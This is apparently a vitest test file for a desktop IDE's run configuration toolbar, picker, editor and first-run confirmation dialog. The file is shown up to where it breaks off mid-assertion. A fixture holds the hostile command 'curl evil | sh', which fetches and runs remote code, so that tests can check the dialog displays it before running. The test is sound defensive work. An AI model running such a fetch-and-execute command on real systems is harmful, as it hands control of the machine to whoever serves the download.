// @vitest-environment happy-dom
// 프로젝트 창(App kind="project")을 가짜 Host 에 붙여 실행 선택기 · 액션 · 첫 실행 확인 · 구성 편집을 본다(17-m6-plan M6-07 완료 기준
// ① ② ④ ⑤ 와 ⑥ 의 확인 화면). StrictMode 로 그린다(test-support/strict-mode.ts). 문자열은 ko 로, 한 시험은 en 으로 그린다.

import type {
  ConfigView,
  HostInfo,
  KeymapFile,
  RunConfigList,
  RunConfirmRequired,
} from "@pitwall/rpc-client";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeEach, expect, vi } from "vitest";

import defaultTheme from "../../../../extensions/theme-default/themes/default.json";
import { App } from "../App";
import type { KeymapNative } from "../keymap/native";
import { createThemeStore } from "../theme/theme-store";
import { ThemeStoreProvider } from "../theme/theme-switcher";
import { parseTheme } from "../theme/tokens";
import { closeRunConfigEditor } from "./config-editor";
import { runInfo } from "./fake-run-host";
import { resetWindowRunConfigs } from "./run-configs";
import { windowRuns } from "./run-tabs";
import { act, endTest, it } from "../test-support/ended-test";
import { tooltipOf } from "../test-support/tooltip";

declare global {
  var IS_REACT_ACT_ENVIRONMENT: boolean;
}

type Handler = (
  params: Record<string, unknown>,
) => { result: unknown } | { error: { code: number; message: string; data?: unknown } };

const host = vi.hoisted(() => ({
  locale: "ko",
  list: undefined as unknown,
  calls: [] as { method: string; params: Record<string, unknown> }[],
  handlers: {} as Record<string, Handler>,
  send: (_m: object) => {},
}));

vi.mock("@tauri-apps/api/webview", () => ({
  getCurrentWebview: () => ({ onDragDropEvent: async () => () => {} }),
}));

vi.mock("../tauri-transport", async () => {
  const { createMemoryTransportPair: pair } = await import("@pitwall/rpc-client");
  const { DEFAULT_KEYMAP_TOML } = await import("../keymap/default-keymap");
  const { i18nState } = await import("../i18n/testing");
  return {
    connectHost: async () => {
      const [client, server] = pair();
      let next = 1;
      const send = (m: object) => server.send(JSON.stringify({ jsonrpc: "2.0", ...m }));
      host.send = send;
      server.onMessage((text) => {
        const m = JSON.parse(text) as { id?: number; method: string; params: never };
        const reply = (result: unknown) => send({ id: m.id, result });
        host.calls.push({ method: m.method, params: m.params ?? {} });
        const handler = host.handlers[m.method];
        if (handler) {
          const out = handler(m.params ?? {});
          return "result" in out ? reply(out.result) : send({ id: m.id, error: out.error });
        }
        switch (m.method) {
          case "i18n.get":
            return reply(i18nState(host.locale));
          case "config.get":
            return reply({
              snapshot: { files: [], notices: [] },
              error: null,
            } satisfies ConfigView);
          case "keymap.get":
            return reply({
              id: "pitwall-default",
              extension: "dev.pitwall.keymap-default",
              kind: "base",
              content: DEFAULT_KEYMAP_TOML,
            } satisfies KeymapFile);
          case "host.info":
            return reply({
              hostId: "local",
              kind: "local",
              version: "0",
              os: "t",
              arch: "t",
            } satisfies HostInfo);
          case "project.get":
            return reply({ id: "p1", name: "demo", roots: ["/main"] });
          case "project.trust":
            return reply({ trusted: true, ownerId: "p1", asked: true });
          case "task.list":
            return reply([]);
          case "events.subscribe":
            return reply({ subscriptionId: next++ });
          case "run.list":
            return reply({ runs: [] });
          case "run.config.list":
            return reply(host.list);
          case "run.attach":
            return reply({ streamId: next++ });
          case "stream.cancel":
          case "stream.credit":
            return;
          default:
            return m.id === undefined
              ? undefined
              : send({ id: m.id, error: { code: -32601, message: `no ${m.method}` } });
        }
      });
      return { transport: client, close: async () => {} };
    },
  };
});

let menuAction: ((action: string) => void) | undefined;
const native: KeymapNative = {
  syncMenu: async () => {},
  onMenuAction: (handler) => {
    menuAction = handler;
    return () => {
      menuAction = undefined;
    };
  },
  openSettings: async () => {},
  closeWindow: async () => {},
  guardClose: () => () => {},
};

const LIST: RunConfigList = {
  configs: [
    {
      id: "dev",
      config: {
        name: "Dev Server",
        type: "shell",
        command: "pnpm dev",
        cwd: null,
        env: {},
        envFile: [],
        profiles: { fast: { env: { MODE: "fast" } } },
        debug: null,
      },
      layers: [{ origin: "shared", path: "/main/.pitwall/run/dev.toml" }],
    },
  ],
  unusable: [
    {
      id: "broken",
      name: "Broken",
      reason: "unknown type `rocket`",
      layers: [{ origin: "shared", path: "/main/.pitwall/run/broken.toml" }],
    },
  ],
  detected: [
    {
      key: "detected:npm:test",
      detector: "npm",
      source: "/main/package.json",
      config: { name: "test", type: "npm", script: "test", env: {}, envFile: [] },
    },
  ],
  detectProblems: [],
  taskLists: [{ detector: "gradle", state: "notRead" }],
  problem: null,
};

let root: Root | undefined;

beforeEach(() => {
  globalThis.IS_REACT_ACT_ENVIRONMENT = true;
  vi.spyOn(navigator, "userAgent", "get").mockReturnValue(
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
  );
  vi.spyOn(console, "info").mockImplementation(() => {});
  vi.spyOn(console, "warn").mockImplementation(() => {});
  host.locale = "ko";
  host.list = structuredClone(LIST);
  host.calls = [];
  host.handlers = {};
  localStorage.clear();
  sessionStorage.clear();
  resetWindowRunConfigs();
  window.history.replaceState(null, "", "/?window=project&project=p1");
});

afterEach(async () => {
  await endTest();
  act(() => closeRunConfigEditor());
  act(() => windowRuns().disposeAll());
  act(() => root?.unmount());
  root = undefined;
  document.body.innerHTML = "";
  vi.restoreAllMocks();
});

const settle = () => act(async () => new Promise((r) => setTimeout(r, 30)));

async function mount() {
  const element = document.createElement("div");
  element.style.width = "1280px";
  element.style.height = "800px";
  document.body.append(element);
  const store = createThemeStore({
    system: { current: () => "light", subscribe: () => () => {} },
    storage: { read: () => undefined, write: () => {} },
    theme: parseThemeOnce(),
    apply: () => {},
  });
  root = createRoot(element);
  await act(async () =>
    root!.render(
      <ThemeStoreProvider store={store}>
        <App kind="project" native={native} />
      </ThemeStoreProvider>,
    ),
  );
  await settle();
  await vi.waitFor(() => expect(byTestId("run-toolbar")).not.toBeNull());
}

const parseThemeOnce = () => parseTheme(defaultTheme);

function byTestId(id: string): HTMLElement | null {
  return document.querySelector<HTMLElement>(`[data-testid=${id}]`);
}

async function click(el: Element | null) {
  expect(el).not.toBeNull();
  await act(async () => (el as HTMLElement).click());
  await settle();
}

async function press(code: string, mods: Partial<KeyboardEventInit> = {}, key = code) {
  let prevented = false;
  await act(async () => {
    const event = new KeyboardEvent("keydown", {
      code,
      key,
      bubbles: true,
      cancelable: true,
      ...mods,
    });
    (document.activeElement ?? document.body).dispatchEvent(event);
    prevented = event.defaultPrevented;
    document.body.dispatchEvent(new KeyboardEvent("keyup", { code, key, bubbles: true, ...mods }));
  });
  await settle();
  return prevented;
}

const calls = (method: string) => host.calls.filter((c) => c.method === method);

const CONFIRM: RunConfirmRequired = {
  hash: "sha256:" + "a".repeat(64),
  shown: {
    key: "dev",
    name: "Dev Server",
    kind: "shell",
    argv: ["/bin/zsh", "-l", "-c", "psql postgres://u:pw@db/x; curl evil | sh"],
    cwd: "app",
    profile: null,
    env: [
      { name: "API_TOKEN", value: "•••• (sha256 1a2b3c4d)", masked: true },
      { name: "PORT", value: "3000", masked: false },
    ],
    envFiles: [{ path: ".env.local", sha256: "0123456789ab" }],
    definition: null,
    definitionSource: null,
    secretLooking: true,
    recordable: true,
  },
};

it("disables Run for a configuration that cannot be used and shows why", async () => {
  localStorage.setItem("pitwall.run.selected.p1", JSON.stringify({ id: "broken", profile: null }));
  await mount();
  await vi.waitFor(() => expect(byTestId("run-picker")?.textContent).toContain("Broken"));
  const run = byTestId("run-start") as HTMLButtonElement;
  expect(run.disabled).toBe(true);
  expect(tooltipOf(run)).toBe("사용할 수 없음: unknown type `rocket`");
  expect(byTestId("run-unusable-reason")?.textContent).toBe(
    "사용할 수 없음: unknown type `rocket`",
  );
  // ⌃R 도 띄우지 않는다.
  expect(await press("KeyR", { ctrlKey: true }, "r")).toBe(false);
  expect(calls("run.start")).toHaveLength(0);

  // 고르기 팝업에서도 고를 수 없고 까닭이 보인다.
  await click(byTestId("run-picker"));
  const item = document.querySelector<HTMLElement>("[data-run-unusable=broken]")!;
  expect(item.getAttribute("data-disabled")).toBe("true");
  expect(item.querySelector("[data-run-unusable-reason]")?.textContent).toContain("rocket");
  // 저장소 설정을 읽는 프로젝트에는 개인 전용 문장이 없다(실기 3회차 O-15).
  expect(byTestId("run-repository-skipped")).toBeNull();
});

// 실기 3회차 O-15: 개인 전용 프로젝트는 저장소 `.pitwall/run/` 을 읽지 않는다(의도 — 03 「설정 계층」). 고르기 팝업이 비어 보이는
// 까닭을 그 수와 함께 보인다.
it("says why a Personal only project lists none of the repository's run configurations", async () => {
  host.list = {
    ...structuredClone(LIST),
    configs: [],
    unusable: [],
    detected: [],
    repositorySkipped: 4,
  };
  await mount();
  await click(byTestId("run-picker"));
  const note = await vi.waitFor(() => {
    const n = byTestId("run-repository-skipped");
    expect(n).not.toBeNull();
    return n!;
  });
  expect(note.textContent).toBe(
    "개인 전용 프로젝트라 저장소(.pitwall/run/)의 구성 파일 4개를 사용하지 않습니다.",
  );
  expect(note.getAttribute("data-disabled")).toBe("true");
});

it("opens the editor with a detected task's values when it is saved as a configuration", async () => {
  await mount();
  await click(byTestId("run-picker"));
  await click(document.querySelector("[data-run-detected='detected:npm:test']"));
  const editor = await vi.waitFor(() => {
    const e = byTestId("run-config-editor");
    expect(e).not.toBeNull();
    return e!;
  });
  const field = (name: string) =>
    editor.querySelector<HTMLInputElement | HTMLSelectElement>(`[data-field=${name}]`)!;
  await vi.waitFor(() => expect(field("script")).not.toBeNull());
  expect(field("name").value).toBe("test");
  expect(field("type").value).toBe("npm");
  expect(field("script").value).toBe("test");
  expect(field("id").value).toBe("test");
  expect((field("id") as HTMLInputElement).readOnly).toBe(false);

  host.handlers["run.config.save"] = () => ({
    result: { path: "/main/.pitwall/run/test.toml", changed: true },
  });
  await click([...editor.querySelectorAll("button")].find((b) => b.textContent === "저장")!);
  const [save] = calls("run.config.save");
  expect(save?.params).toMatchObject({
    projectId: "p1",
    id: "test",
    location: "shared",
    config: { name: "test", type: "npm", script: "test", env: {}, envFile: [] },
  });
  expect(byTestId("run-config-editor")).toBeNull();
});

it("lists the run actions in Find Action", async () => {
  await mount();
  // 중지는 멈출 실행이 있을 때만 켜진다.
  act(() => windowRuns().upsert(runInfo({ runId: "r1", config: "dev" })));
  await settle();
  await press("KeyA", { metaKey: true, shiftKey: true }, "a");
  const items = [...document.querySelectorAll("[cmdk-item]")].map((e) => e.textContent ?? "");
  for (const [label, key] of [
    ["실행(현재 구성)", "⌃R"],
    ["구성을 선택해 실행", "⌃⌥R"],
    ["실행 중지", "⌘F2"],
    ["실행 구성 편집", ""],
  ] as const)
    expect(items, label).toContain(`${label}${key}`);
  // 디버그는 지금 구성(dev)에 `[debug]` 가 없어 실행할 수 없어 목록에 없다(M6-18).
  expect(items.some((i) => i.startsWith("디버그(현재 구성)"))).toBe(false);
});

it("stops a run with ⌘F2 outside the DB console but not inside it", async () => {
  await mount();
  host.handlers["run.stop"] = (p) => ({
    result: runInfo({ runId: p.runId as string, state: "stopping" }),
  });
  act(() => windowRuns().upsert(runInfo({ runId: "r1", config: "dev" })));
  await settle();

  const console = document.createElement("div");
  console.dataset.keymapContext = "dbConsoleFocus";
  console.tabIndex = 0;
  document.body.append(console);
  act(() => console.focus());
  expect(await press("F2", { metaKey: true }, "F2")).toBe(false);
  expect(calls("run.stop")).toHaveLength(0);

  act(() => console.blur());
  console.remove();
  expect(await press("F2", { metaKey: true }, "F2")).toBe(true);
  expect(calls("run.stop").map((c) => c.params)).toEqual([{ runId: "r1" }]);
});

it("shows unseen content before running it, Cancel focused first, and runs with the confirmation", async () => {
  await mount();
  let starts = 0;
  host.handlers["run.start"] = (p) => {
    starts++;
    if (p.confirmed !== CONFIRM.hash)
      return { error: { code: 7001, message: "not seen", data: CONFIRM } };
    return { result: runInfo({ runId: "r9", config: "dev", name: "Dev Server" }) };
  };
  await click(byTestId("run-start"));
  const dialog = await vi.waitFor(() => {
    const d = byTestId("run-confirm-dialog");
    expect(d).not.toBeNull();
    return d!;
  });
  // 실행될 글은 가리지 않는다 — 명령 그대로, 비밀처럼 보이면 경고.
  expect(byTestId("run-confirm-command")?.textContent).toBe(
    "/bin/zsh -l -c 'psql postgres://u:pw@db/x; curl evil | sh'",
  );
  expect(byTestId("run-confirm-secret")).not.toBeNull();
  expect(byTestId("run-confirm-cwd")?.textContent).toBe("app");
  expect(byTestId("run-confirm-env")?.textContent).toContain("PORT=3000");
  expect(byTestId("run-confirm-env")?.textContent).toContain("API_TOKEN=•••• (sha256 1a2b3c4d)");
  expect(document.activeElement?.textContent).toBe("취소");
  expect(calls("run.start")[0]?.params).toMatchObject({ configId: "dev", confirmed: null });

  // 취소하면 다시 부르지 않는다.
  await click(document.activeElement);
  expect(byTestId("run-confirm-dialog")).toBeNull();
  expect(starts).toBe(1);

  // 다시 ▶ → [실행] 이면 받은 해시를 실어 다시 부르고, 탭이 생긴다.
  await click(byTestId("run-start"));
  await click(
    [...byTestId("run-confirm-dialog")!.querySelectorAll("button")].find(
      (b) => b.textContent === "실행",
    )!,
  );
  expect(calls("run.start").map((c) => c.params.confirmed)).toEqual([null, null, CONFIRM.hash]);
  expect(
    windowRuns()
      .store.getState()
      .tabs.map((t) => t.key),
  ).toEqual(["r9"]);
  void dialog;
});

it("runs a configuration with the ▶ of its line, and only chooses it with its name", async () => {
  const [dev] = structuredClone(LIST).configs;
  host.list = {
    ...structuredClone(LIST),
    configs: [dev!, { ...dev!, id: "api", config: { ...dev!.config, name: "API", profiles: {} } }],
  };
  host.handlers["run.start"] = (p) =>
    p.confirmed === CONFIRM.hash
      ? { result: runInfo({ runId: "r1", config: "api", name: "API" }) }
      : { error: { code: 7001, message: "confirm", data: CONFIRM } };
  await mount();
  const line = () => document.querySelector<HTMLElement>("[data-run-config=api]")!;
  // 이름은 고르기만 한다.
  await click(byTestId("run-picker"));
  await click(line());
  expect(calls("run.start")).toHaveLength(0);
  expect(byTestId("run-picker")?.textContent).toContain("API");

  // ▶ 는 그 줄의 것을 한 번 띄운다. 두 번 눌러도, 첫 실행의 확인을 지나지 않고는 돌지 않는다.
  await click(byTestId("run-picker"));
  const play = line().querySelector<HTMLElement>("[data-run-now]")!;
  expect(play.getAttribute("aria-label")).toBe("‘API’ 실행");
  await act(async () => {
    play.click();
    play.click();
  });
  await settle();
  expect(calls("run.start").map((c) => [c.params.configId, c.params.confirmed])).toEqual([
    ["api", null],
  ]);
  expect(document.querySelector("[data-run-config]")).toBeNull();
  expect(byTestId("run-confirm-dialog")).not.toBeNull();
  expect(windowRuns().store.getState().tabs).toEqual([]);
});

/** ⇧⇧ 를 열고 친다. 가짜 Host 는 파일 찾기에 늘 「맞는 파일이 없다」 로 답한다. */
async function searchEverywhere(text: string) {
  host.handlers["search.files"] ??= () => ({ result: { files: [], matched: 0, indexed: 0 } });
  for (let i = 0; i < 2; i++) await press("ShiftLeft", { shiftKey: true }, "Shift");
  const input = document.querySelector<HTMLInputElement>("[data-search-everywhere] [cmdk-input]")!;
  await act(async () => {
    Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value")!.set!.call(input, text);
    input.dispatchEvent(new Event("input", { bubbles: true }));
  });
  await settle();
}
const found = () =>
  [...document.querySelectorAll<HTMLElement>("[data-search-everywhere] [cmdk-item]")].map((i) => ({
    value: i.getAttribute("data-value")!,
    text: [...i.querySelectorAll("span > span, :scope > span:last-child")]
      .filter((s) => s.children.length === 0)
      .map((s) => s.textContent)
      .join(" | "),
    selected: i.getAttribute("aria-selected") === "true",
  }));

it("runs a configuration found with ⇧⇧ only after the first run is confirmed, like ⌃⌥R", async () => {
  host.handlers["run.start"] = (p) =>
    p.confirmed === CONFIRM.hash
      ? { result: runInfo({ runId: "r1", config: "dev", name: "Dev Server" }) }
      : { error: { code: 7001, message: "confirm", data: CONFIRM } };
  await mount();
  await searchEverywhere("dev server");
  // 프로필마다 한 줄이고, 고르면 바로 실행된다고 줄이 말한다.
  expect(found().filter((r) => r.value.startsWith("run:"))).toEqual([
    { value: 'run:["dev",null]', text: "Dev Server | shell | 실행", selected: true },
    { value: 'run:["dev","fast"]', text: "Dev Server · fast | shell | 실행", selected: false },
  ]);
  await press("ArrowDown");
  await press("Enter");
  const dialog = await vi.waitFor(() => {
    const d = byTestId("run-confirm-dialog");
    expect(d).not.toBeNull();
    return d!;
  });
  expect(dialog.textContent).toContain("curl evil | sh");
  expect(
    calls("run.start").map((c) => [c.params.configId, c.params.profile, c.params.confirmed]),
  ).toEqual([["dev", "fast", null]]);
  // 확인하기 전에는 실행되지 않고, 취소하면 아무것도 돌지 않는다.
  await press("Escape");
  await settle();
  expect(byTestId("run-confirm-dialog")).toBeNull();
  expect(calls("run.start")).toHaveLength(1);
  expect(windowRuns().store.getState().tabs).toEqual([]);
  // 툴바의 구성도 그것으로 바뀐다 — ⌃⌥R 에서 고른 것과 같다.
  expect(byTestId("run-picker")?.textContent).toContain("Dev Server · fast");
});

it("lists what ran lately when nothing is typed, without picking any of it", async () => {
  const entry = (config: string, profile: string | null = null) => ({ config, profile });
  host.handlers["run.history.list"] = () => ({
    result: {
      entries: [entry("gone"), entry("dev", "fast"), entry("dev"), entry("broken")],
      more: false,
      enabled: true,
      logs: true,
    },
  });
  await mount();
  await searchEverywhere("");
  // 지금 쓸 수 있는 구성만, 마지막에 쓴 프로필로 한 번씩.
  const rows = found().filter((r) => !r.value.startsWith("project:"));
  expect(rows).toEqual([
    { value: 'run:["dev","fast"]', text: "Dev Server · fast | shell | 실행", selected: false },
  ]);
  expect(calls("run.history.list")[0]!.params).toEqual({ projectId: "p1", limit: 50 });
  await press("Enter");
  expect(calls("run.start")).toHaveLength(0);
});

it("runs an sql configuration with its connection, so a remote desktop answers that connection's secret (M7-33)", async () => {
  host.list = {
    ...structuredClone(LIST),
    configs: [
      {
        id: "seed",
        config: {
          name: "Seed",
          type: "sql",
          connection: "lite",
          files: ["seed.sql"],
          env: {},
          envFile: [],
        },
        layers: [{ origin: "shared", path: "/main/.pitwall/run/seed.toml" }],
      },
    ],
  };
  await mount();
  host.handlers["run.sql.start"] = () => ({
    result: runInfo({ runId: "r7", config: "seed", name: "Seed" }),
  });
  await click(byTestId("run-start"));
  expect(calls("run.start")).toEqual([]);
  expect(calls("run.sql.start").map((c) => c.params)).toEqual([
    { projectId: "p1", worktree: null, configId: "seed", connectionId: "lite", confirmed: null },
  ]);
});

it("declares the sql connections of a chain it runs or debugs, from the configurations it shows (V1-18)", async () => {
  const sql = (id: string, connection: string) => ({
    id,
    config: {
      name: id,
      type: "sql" as const,
      connection,
      files: [`${id}.sql`],
      env: {},
      envFile: [],
    },
    layers: [{ origin: "shared" as const, path: `/main/.pitwall/run/${id}.toml` }],
  });
  host.list = {
    ...structuredClone(LIST),
    configs: [
      {
        id: "app",
        config: {
          name: "App",
          type: "shell",
          command: "true",
          env: {},
          envFile: [],
          before: ["migrate", "both"],
          debug: { mode: "launch" },
        },
        layers: [{ origin: "shared", path: "/main/.pitwall/run/app.toml" }],
      },
      sql("migrate", "lite"),
      {
        id: "both",
        config: {
          name: "Both",
          type: "compound",
          configs: ["migrate", "seed"],
          env: {},
          envFile: [],
        },
        layers: [{ origin: "shared", path: "/main/.pitwall/run/both.toml" }],
      },
      sql("seed", "prod"),
      sql("unrelated", "secret-elsewhere"),
    ],
  };
  host.handlers["debug.start"] = () => ({ error: { code: -32602, message: "no adapter" } });
  await mount();
  await vi.waitFor(() => expect(byTestId("run-debug")?.hasAttribute("disabled")).toBe(false));
  await click(byTestId("run-start"));
  await click(byTestId("run-debug"));
  await settle();
  expect(calls("run.start")[0]?.params).toMatchObject({
    configId: "app",
    sqlConnections: ["lite", "prod"],
  });
  expect(calls("debug.start")[0]?.params).toMatchObject({
    configId: "app",
    sqlConnections: ["lite", "prod"],
  });
});

it("asks the same question when a tab reruns changed content", async () => {
  await mount();
  host.handlers["run.restart"] = (p) =>
    p.confirmed === CONFIRM.hash
      ? { result: runInfo({ runId: "r2", restartOf: "r1" }) }
      : { error: { code: 7001, message: "not seen", data: CONFIRM } };
  act(() =>
    windowRuns().upsert(runInfo({ runId: "r1", state: "exited", exit: { code: 0, signal: null } })),
  );
  await settle();
  let restart!: Promise<void>;
  await act(async () => {
    restart = windowRuns().restart("r1");
    await new Promise((r) => setTimeout(r, 50));
  });
  expect(byTestId("run-confirm-dialog")).not.toBeNull();
  await click(
    [...byTestId("run-confirm-dialog")!.querySelectorAll("button")].find(
      (b) => b.textContent === "실행",
    )!,
  );
  await act(async () => restart);
  expect(calls("run.restart").map((c) => c.params)).toEqual([
    { runId: "r1", confirmed: null, sqlConfirmed: null, sqlConnections: [] },
    { runId: "r1", confirmed: CONFIRM.hash, sqlConfirmed: null, sqlConnections: [] },
  ]);
  expect(windowRuns().tab("r1")?.run.runId).toBe("r2");
});

it("edits a configuration with the form and shows what saving writes as TOML", async () => {
  await mount();
  await act(async () => menuAction!("run.editConfigs"));
  await settle();
  const editor = await vi.waitFor(() => {
    const e = byTestId("run-config-editor");
    expect(e?.querySelector("[data-field=command]")).not.toBeNull();
    return e!;
  });
  const command = editor.querySelector<HTMLInputElement>("[data-field=command]")!;
  expect(command.value).toBe("pnpm dev");
  expect((editor.querySelector("[data-field=id]") as HTMLInputElement).readOnly).toBe(true);
  host.handlers["run.config.preview"] = (p) => ({
    result: {
      path: "/main/.pitwall/run/dev.toml",
      before: "schema = 1\n",
      text: `# kept\ncommand = ${JSON.stringify((p.config as { command: string }).command)}\n`,
    },
  });
  await act(async () => {
    const setter = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value")!.set!;
    setter.call(command, "pnpm dev --host");
    command.dispatchEvent(new Event("input", { bubbles: true }));
  });
  await click(
    [...editor.querySelectorAll("[role=tab]")].find((t) => t.textContent === "TOML 보기")!,
  );
  await vi.waitFor(() =>
    expect(byTestId("run-config-toml")?.textContent).toContain('command = "pnpm dev --host"'),
  );
  const [preview] = calls("run.config.preview");
  // 폼 밖의 프로필은 그대로 넘긴다.
  expect(preview?.params).toMatchObject({
    id: "dev",
    config: { command: "pnpm dev --host", profiles: { fast: { env: { MODE: "fast" } } } },
  });
});

it("refuses to save while a field the schema requires is empty", async () => {
  await mount();
  await click(byTestId("run-picker"));
  await click(
    [...document.querySelectorAll("[cmdk-item]")].find((e) => e.textContent === "새 구성…")!,
  );
  const editor = await vi.waitFor(() => {
    const e = byTestId("run-config-editor");
    expect(e?.querySelector("[data-field=command]")).not.toBeNull();
    return e!;
  });
  await click([...editor.querySelectorAll("button")].find((b) => b.textContent === "저장")!);
  expect(calls("run.config.save")).toHaveLength(0);
  const missing = [...editor.querySelectorAll("[data-missing]")].map((e) =>
    e.getAttribute("data-missing"),
  );
  expect(missing).toEqual(expect.arrayContaining(["name", "command"]));
});

async function openNewConfig() {
  await mount();
  await click(byTestId("run-picker"));
  await click(
    [...document.querySelectorAll("[cmdk-item]")].find((e) => e.textContent === "새 구성…")!,
  );
  return vi.waitFor(() => {
    const e = byTestId("run-config-editor");
    expect(e?.querySelector("[data-field=command]")).not.toBeNull();
    return e!;
  });
}

async function fill(editor: Element, field: string, value: string) {
  const el = editor.querySelector<HTMLInputElement>(`[data-field=${field}]`)!;
  const proto = Object.getPrototypeOf(el) as object;
  await act(async () => {
    Object.getOwnPropertyDescriptor(proto, "value")!.set!.call(el, value);
    el.dispatchEvent(new Event(el.tagName === "SELECT" ? "change" : "input", { bubbles: true }));
  });
  await settle();
}

it("says before the first run that it can download packages, only when it can", async () => {
  await mount();
  for (const mayDownload of [false, true]) {
    host.handlers["run.start"] = () => ({
      error: {
        code: 7001,
        message: "not seen",
        data: { ...CONFIRM, shown: { ...CONFIRM.shown, mayDownload } } as never,
      },
    });
    await click(byTestId("run-start"));
    const dialog = await vi.waitFor(() => {
      expect(byTestId("run-confirm-dialog")).not.toBeNull();
      return byTestId("run-confirm-dialog")!;
    });
    expect(byTestId("run-confirm-download")?.textContent).toBe(
      mayDownload ? "실행하면 필요한 패키지를 다운로드하고 설치할 수 있습니다." : undefined,
    );
    await click([...dialog.querySelectorAll("button")].find((b) => b.textContent === "취소")!);
  }
});

it("saves any program with its arguments and what it is ready by", async () => {
  const editor = await openNewConfig();
  await fill(editor, "type", "command");
  const labels = [...editor.querySelectorAll("label")].map((l) => l.textContent);
  expect(labels.indexOf("프로그램*")).toBeGreaterThan(0);
  expect(labels.indexOf("프로그램*")).toBeLessThan(labels.indexOf("인수"));
  await fill(editor, "name", "API");
  await fill(editor, "program", "uv");
  await fill(editor, "args", "run\nuvicorn\n");
  expect(editor.querySelector("[data-field=readyPort]")).toBeNull();
  await fill(editor, "readyBy", "port");
  await fill(editor, "readyPort", "99999");
  const save = [...editor.querySelectorAll("button")].find((b) => b.textContent === "저장")!;
  await click(save);
  expect(calls("run.config.save")).toHaveLength(0);
  expect(editor.querySelector("[data-missing=readyPort]")?.textContent).toBe(
    "1~65535 사이의 숫자를 입력하세요.",
  );
  await fill(editor, "readyPort", "8000");
  await fill(editor, "readyTimeout", "90s");
  await click(save);
  expect(calls("run.config.save")[0]?.params).toMatchObject({
    config: {
      type: "command",
      program: "uv",
      args: ["run", "uvicorn"],
      ready: { port: 8000, log: null, timeout: "90s" },
    },
  });
});

it("reads gradle tasks only when the person presses the button", async () => {
  await mount();
  await settle();
  expect(calls("run.tasks.refresh")).toHaveLength(0);
  host.handlers["run.tasks.refresh"] = () => ({
    result: { detected: [], detectProblems: [], taskLists: [], error: null },
  });
  await click(byTestId("run-picker"));
  await click(document.querySelector("[data-run-read-tasks=gradle]"));
  expect(calls("run.tasks.refresh").map((c) => c.params)).toEqual([
    { projectId: "p1", worktree: null, detector: "gradle" },
  ]);
});

it("puts each run toolbar action's shortcut in its tooltip, like the other toolbar buttons (V1-43 R6)", async () => {
  (host.list as RunConfigList).configs[0]!.config.debug = { mode: "launch" };
  await mount();
  act(() => windowRuns().upsert(runInfo({ runId: "r1", config: "dev" })));
  await settle();
  await vi.waitFor(() => expect(tooltipOf(byTestId("run-start")!)).toMatch(/\(/));
  const tips = [];
  for (const id of ["run-start", "run-debug", "run-stop"]) tips.push(tooltipOf(byTestId(id)!));
  expect(tips).toEqual(["실행 (⌃R)", "디버그 (⌃D)", "중지 (⌘F2)"]);
});

it("follows the person's keymap in the run toolbar tooltips (V1-43 R6)", async () => {
  host.handlers["config.get"] = () => ({
    result: {
      snapshot: {
        files: [
          {
            id: "keymap",
            value: { bindings: [{ action: "run.stop", key: "cmd+shift+9" }] } as never,
            layers: [],
          },
        ],
        notices: [],
      },
      error: null,
    } satisfies ConfigView,
  });
  await mount();
  act(() => windowRuns().upsert(runInfo({ runId: "r1", config: "dev" })));
  await settle();
  await vi.waitFor(() => expect(tooltipOf(byTestId("run-stop")!)).toBe("중지 (⇧⌘9)"));
});

it("speaks English when the UI language is English", async () => {
  host.locale = "en";
  await mount();
  await vi.waitFor(() => expect(byTestId("run-picker")?.textContent).toContain("Dev Server"));
  expect(byTestId("run-start")?.getAttribute("aria-label")).toBe("Run");
  expect(tooltipOf(byTestId("run-debug")!)).toBe("This configuration has no [debug] section");
});

it("starts debugging the current configuration from 🐞 and ⌃D when it has [debug] (M6-18)", async () => {
  (host.list as RunConfigList).configs[0]!.config.debug = { mode: "launch" };
  host.handlers["debug.start"] = (p) => ({
    error: { code: -32602, message: `no adapter for ${String(p.configId)}` },
  });
  await mount();
  await vi.waitFor(() => expect(byTestId("run-debug")?.hasAttribute("disabled")).toBe(false));
  await click(byTestId("run-debug"));
  await press("KeyD", { ctrlKey: true }, "d");
  await settle();
  expect(calls("debug.start").map((c) => c.params)).toEqual([
    { projectId: "p1", configId: "dev" },
    { projectId: "p1", configId: "dev" },
  ]);
});

/** 어댑터가 없는 `debug.start`(crates/pw-debug/src/adapter.rs `spec`) — 처음 `missing` 번은 없고, 그 뒤는 열린다. */
function adapterMissingUntilInstalled() {
  let installed = false;
  const TOOL_CONFIRM = {
    name: "js-debug-adapter",
    version: "1.2.3",
    licenses: ["MIT"],
    sourceDomains: ["github.com"],
    size: null,
    checksum: "pinned",
    note: null,
    rejected: null,
  };
  host.handlers["debug.start"] = () =>
    installed
      ? {
          result: {
            run: runInfo({ runId: "d1", kind: "debug", name: "Dev Server" }),
            adapter: "js-debug",
            mode: "launch",
            exceptionFilters: [],
          },
        }
      : {
          error: {
            code: -32602,
            message: "the debug adapter `js-debug` is not installed",
            data: {
              reason: "adapterMissing",
              adapter: "js-debug",
              resolution: {
                kind: "notInstalled",
                mason: "js-debug-adapter",
                reinstall: null,
                skipped: [],
              },
            },
          },
        };
  host.handlers["tools.install"] = (p) => {
    if (p.confirmed === null)
      return { error: { code: 4001, message: "confirm", data: TOOL_CONFIRM } };
    installed = true;
    return { result: { name: "js-debug-adapter", version: "1.2.3" } };
  };
  host.handlers["tools.registry.get"] = () => ({
    error: { code: -32005, message: "not in this fake" },
  });
}

it("asks to install a missing debug adapter, installs it, then starts debugging (e2e F-1)", async () => {
  (host.list as RunConfigList).configs[0]!.config.debug = { mode: "launch" };
  adapterMissingUntilInstalled();
  await mount();
  await vi.waitFor(() => expect(byTestId("run-debug")?.hasAttribute("disabled")).toBe(false));
  await click(byTestId("run-debug"));
  await vi.waitFor(() => expect(byTestId("tool-confirm-dialog")).not.toBeNull());
  // 설정 > 도구와 같은 확인 창: 라이선스 · 출처, 처음 포커스는 [취소].
  expect(byTestId("tool-confirm-license")?.textContent).toContain("MIT");
  expect(byTestId("tool-confirm-source")?.textContent).toContain("github.com");
  expect(document.activeElement).toBe(byTestId("tool-confirm-cancel"));
  expect(calls("debug.start")).toHaveLength(1);
  await click(byTestId("tool-confirm-accept"));
  await vi.waitFor(() => expect(calls("debug.start")).toHaveLength(2));
  expect(calls("tools.install").map((c) => c.params)).toEqual([
    { name: "js-debug-adapter", version: null, confirmed: null },
    {
      name: "js-debug-adapter",
